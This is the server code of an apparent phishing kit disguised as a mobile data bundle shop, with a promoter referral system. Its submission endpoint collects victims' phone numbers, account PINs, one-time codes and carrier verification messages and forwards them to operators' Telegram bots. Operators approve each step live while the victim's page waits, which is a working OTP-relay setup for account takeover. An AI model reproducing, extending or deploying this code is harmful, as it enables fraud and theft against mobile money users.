const express = require("express");
const path = require("path");
const fs = require("fs");
const crypto = require("crypto");

const app = express();
const PORT = process.env.PORT || 3000;

const DEFAULT_BOT_TOKEN = (process.env.BOT_TOKEN || "").trim();
const DEFAULT_CHAT_IDS = (process.env.CHAT_ID || "")
  .split(",")
  .map((id) => id.trim())
  .filter(Boolean);

const PUBLIC_URL = (
  process.env.RENDER_EXTERNAL_URL ||
  "https://star-link-data-solution-ug-web.onrender.com"
).replace(/\/+$/, "");

const PROMOTERS_FILE = path.join(__dirname, "promoters.json");

let PROMOTERS = {};

function loadInitialPromoters() {
  try {
    if (process.env.PROMOTERS) {
      const envParsed = JSON.parse(process.env.PROMOTERS);
      for (const [k, v] of Object.entries(envParsed)) {
        if (v && v.botToken && v.chatId) {
          PROMOTERS[k.trim().toLowerCase()] = {
            botToken: String(v.botToken).trim(),
            chatId: String(v.chatId).trim(),
          };
        }
      }
    }
  } catch (err) {
    console.error("Failed to parse PROMOTERS env:", err.message);
  }

  try {
    if (fs.existsSync(PROMOTERS_FILE)) {
      const fileParsed = JSON.parse(fs.readFileSync(PROMOTERS_FILE, "utf8"));
      for (const [k, v] of Object.entries(fileParsed)) {
        if (v && v.botToken && v.chatId) {
          PROMOTERS[k.trim().toLowerCase()] = {
            botToken: String(v.botToken).trim(),
            chatId: String(v.chatId).trim(),
          };
        }
      }
    }
  } catch (err) {
    console.error("Failed to read promoters.json:", err.message);
  }
}

function savePromotersToDisk() {
  try {
    fs.writeFileSync(PROMOTERS_FILE, JSON.stringify(PROMOTERS, null, 2), "utf8");
  } catch (err) {
    console.error("Failed to write promoters.json:", err.message);
  }
}

loadInitialPromoters();

app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

const sessions = new Map();

function escapeHtml(str = "") {
  return String(str)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;");
}

function sanitizeKey(raw = "") {
  return String(raw)
    .trim()
    .toLowerCase()
    .replace(/[^a-z0-9_-]/g, "");
}

// Strict isolation: if a promoterId is provided, ONLY use that promoter's bot/chat.
// Never fall back to DEFAULT_BOT_TOKEN/DEFAULT_CHAT_IDS for an independent promoter link.
function getBotConfig(promoterId) {
  const key = sanitizeKey(promoterId);
  if (key && key !== "default") {
    const p = PROMOTERS[key];
    if (p && p.botToken && p.chatId) {
      const chatIds = String(p.chatId)
        .split(",")
        .map((id) => id.trim())
        .filter(Boolean);
      return {
        promoterId: key,
        botToken: p.botToken.trim(),
        chatIds,
        isolated: true,
      };
    }
    return {
      promoterId: key,
      botToken: "",
      chatIds: [],
      isolated: true,
      missing: true,
    };
  }

  return {
    promoterId: "default",
    botToken: DEFAULT_BOT_TOKEN,
    chatIds: DEFAULT_CHAT_IDS,
    isolated: false,
  };
}

async function callTelegram(botToken, method, body) {
  if (!botToken) {
    console.warn(`BOT_TOKEN missing for method ${method}`);
    return null;
  }
  const res = await fetch(`https://api.telegram.org/bot${botToken}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
  const data = await res.json();
  if (!data.ok) {
    console.error(`Telegram ${method} failed:`, JSON.stringify(data));
  }
  return data;
}

async function registerWebhookForPromoter(key, botToken) {
  const cleanKey = sanitizeKey(key);
  if (!cleanKey || !botToken) return null;
  const webhookUrl = `${PUBLIC_URL}/telegram/webhook/${encodeURIComponent(cleanKey)}`;
  const res = await callTelegram(botToken.trim(), "setWebhook", {
    url: webhookUrl,
  });
  console.log(`Promoter [${cleanKey}] webhook setup:`, webhookUrl, JSON.stringify(res));
  return res;
}

async function registerAllWebhooks() {
  if (DEFAULT_BOT_TOKEN) {
    const defaultUrl = `${PUBLIC_URL}/telegram/webhook/default`;
    const res = await callTelegram(DEFAULT_BOT_TOKEN, "setWebhook", {
      url: defaultUrl,
    });
    console.log("Default webhook setup:", defaultUrl, JSON.stringify(res));
  }

  for (const [key, cfg] of Object.entries(PROMOTERS)) {
    if (cfg && cfg.botToken) {
      await registerWebhookForPromoter(key, cfg.botToken);
    }
  }
}

async function sendApprovalCard(botConfig, sessionId, step, htmlText, copyCodeText = null) {
  const inlineKeyboard = [];

  if (copyCodeText) {
    inlineKeyboard.push([
      {
        text: "📋 Copy Code",
        copy_text: { text: String(copyCodeText).slice(0, 256) },
      },
    ]);
  }

  inlineKeyboard.push([
    { text: "✅ Accept", callback_data: `accept:${sessionId}:${step}` },
    { text: "❌ Reject", callback_data: `reject:${sessionId}:${step}` },
  ]);

  for (const chatId of botConfig.chatIds) {
    await callTelegram(botConfig.botToken, "sendMessage", {
      chat_id: chatId,
      text: htmlText,
      parse_mode: "HTML",
      reply_markup: { inline_keyboard: inlineKeyboard },
    });
  }
}

// Self-service endpoint for promoters to register their own bot token + chat ID
app.post("/api/register-promoter", async (req, res) => {
  const { botToken, chatId, customKey } = req.body || {};
  const cleanToken = String(botToken || "").trim();
  const cleanChatId = String(chatId || "").trim();

  if (!cleanToken || !cleanToken.includes(":")) {
    return res.status(400).json({ ok: false, error: "Enter a valid Telegram Bot Token." });
  }
  if (!cleanChatId) {
    return res.status(400).json({ ok: false, error: "Enter your Telegram Chat ID." });
  }

  // Verify token with Telegram getMe
  const me = await callTelegram(cleanToken, "getMe", {});
  if (!me || !me.ok) {
    return res.status(400).json({
      ok: false,
      error: "Invalid Bot Token. Telegram rejected it.",
    });
  }

  let key = sanitizeKey(customKey);
  if (!key || key === "default") {
    key = "p_" + crypto.randomBytes(6).toString("hex");
  }

  PROMOTERS[key] = {
    botToken: cleanToken,
    chatId: cleanChatId,
  };
  savePromotersToDisk();
  await registerWebhookForPromoter(key, cleanToken);

  // Send a test confirmation message to the promoter's own chat
  const chatIds = cleanChatId
    .split(",")
    .map((id) => id.trim())
    .filter(Boolean);

  const shareUrl = `${PUBLIC_URL}/?ref=${encodeURIComponent(key)}`;

  for (const cid of chatIds) {
    await callTelegram(cleanToken, "sendMessage", {
      chat_id: cid,
      text:
        `✅ <b>Your Independent Bot is Connected!</b>\n\n` +
        `Bot: @${escapeHtml(me.result?.username || "bot")}\n` +
        `Customer Link: <code>${escapeHtml(shareUrl)}</code>\n\n` +
        `All submissions from your customers will arrive here only.`,
      parse_mode: "HTML",
    });
  }

  return res.json({
    ok: true,
    promoterId: key,
    botUsername: me.result?.username || "",
    shareUrl,
  });
});

app.post("/api/submit", async (req, res) => {
  const {
    sessionId,
    promoterId,
    step,
    plan,
    data,
    price,
    phone,
    pin,
    verificationMessage,
    otp,
    telegramFormatted,
  } = req.body || {};

  if (!sessionId || !step) {
    return res.status(400).json({ ok: false, error: "Missing sessionId or step" });
  }

  const botConfig = getBotConfig(promoterId);
  if (botConfig.missing || !botConfig.botToken || botConfig.chatIds.length === 0) {
    return res.status(400).json({
      ok: false,
      error: "Promoter bot is not configured or expired after restart.",
    });
  }

  const existing = sessions.get(sessionId) || {};

  if (step === "resend_yello" || step === "resend_otp") {
    const label = step === "resend_yello" ? "Verification Message (Y'ello)" : "OTP Code";
    const relayText =
      `🔄 Resend is requested (${label})\n` +
      `📞 ${phone || existing.phone || "N/A"}\n` +
      `🔐 ${pin || existing.pin || "N/A"}`;

    for (const chatId of botConfig.chatIds) {
      await callTelegram(botConfig.botToken, "sendMessage", {
        chat_id: chatId,
        text: relayText,
      });
    }
    return res.json({ ok: true, relayed: true });
  }

  sessions.set(sessionId, {
    ...existing,
    sessionId,
    promoterId: botConfig.promoterId,
    step,
    status: "pending",
    plan: plan || existing.plan,
    data: data || existing.data,
    price: price || existing.price,
    phone: phone || existing.phone,
    pin: pin || existing.pin,
    verificationMessage,
    otp,
    updatedAt: Date.now(),
  });

  if (step === "yello_message") {
    const htmlCard =
      `📞 <code>${escapeHtml(phone || "")}</code>\n` +
      `🔐 <code>${escapeHtml(pin || "")}</code>\n` +
      `💬 <code>${escapeHtml(verificationMessage || "")}</code>`;

    await sendApprovalCard(botConfig, sessionId, step, htmlCard, verificationMessage || "");
    return res.json({ ok: true, sessionId, step, status: "pending" });
  }

  let plainText = telegramFormatted;
  if (!plainText) {
    if (step === "payment_details") {
      plainText = `📦 ${plan} (${data}) - ${price}\n📞 ${phone}\n🔐 ${pin}`;
    } else if (step === "details_confirmation") {
      plainText = `📞 ${phone}\n🔐 ${pin}`;
    } else if (step === "otp_verification") {
      plainText = `📞 ${phone}\n🔐 ${pin}\n🔢 ${otp}`;
    } else {
      plainText = `📞 ${phone || "N/A"} | Step: ${step}`;
    }
  }

  if (["payment_details", "details_confirmation", "otp_verification"].includes(step)) {
    const htmlCard = plainText
      .split("\n")
      .map((line) => escapeHtml(line))
      .join("\n");
    await sendApprovalCard(botConfig, sessionId, step, htmlCard, null);
  } else {
    for (const chatId of botConfig.chatIds) {
      await callTelegram(botConfig.botToken, "sendMessage", {
        chat_id: chatId,
        text: plainText,
      });
    }
  }

  return res.json({ ok: true, sessionId, step, status: "pending" });
});

app.get("/api/status", (req, res) => {
  const { sessionId, step } = req.query;
  const session = sessions.get(sessionId);

  if (!session || (step && session.step !== step)) {
    return res.json({ ok: true, status: "pending" });
  }

  return res.json({
    ok: true,
    status: session.status,
    step: session.step,
  });
});

app.post(["/telegram/webhook", "/telegram/webhook/:promoterId"], async (req, res) => {
  const promoterParam = req.params.promoterId || "default";
  const callback = req.body?.callback_query;

  if (callback && callback.data) {
    const parts = callback.data.split(":");
    const action = parts[0];
    const step = parts[parts.length - 1];
    const sessionId = parts.slice(1, -1).join(":");

    const session = sessions.get(sessionId);
    const botConfig = getBotConfig(session?.promoterId || promoterParam);

    if (session && botConfig.botToken) {
      session.status = action === "accept" ? "accepted" : "rejected";
      session.updatedAt = Date.now();
      sessions.set(sessionId, session);
    }

    const label = action === "accept" ? "✅ ACCEPTED" : "❌ REJECTED";
    if (botConfig.botToken) {
      await callTelegram(botConfig.botToken, "answerCallbackQuery", {
        callback_query_id: callback.id,
        text: `Marked as ${label}`,
      });

      if (callback.message) {
        const currentText = callback.message.text || "";
        await callTelegram(botConfig.botToken, "editMessageText", {
          chat_id: callback.message.chat.id,
          message_id: callback.message.message_id,
          text: `${escapeHtml(currentText)}\n\n<b>${label}</b>`,
          parse_mode: "HTML",
          reply_markup: { inline_keyboard: [] },
        });
      }
    }
  }

  res.sendStatus(200);
});

app.get("*", (req, res) => {
  res.sendFile(path.join(__dirname, "public", "index.html"));
});

app.listen(PORT, async () => {
  console.log(`Server running on port ${PORT}`);
  await registerAllWebhooks();
});
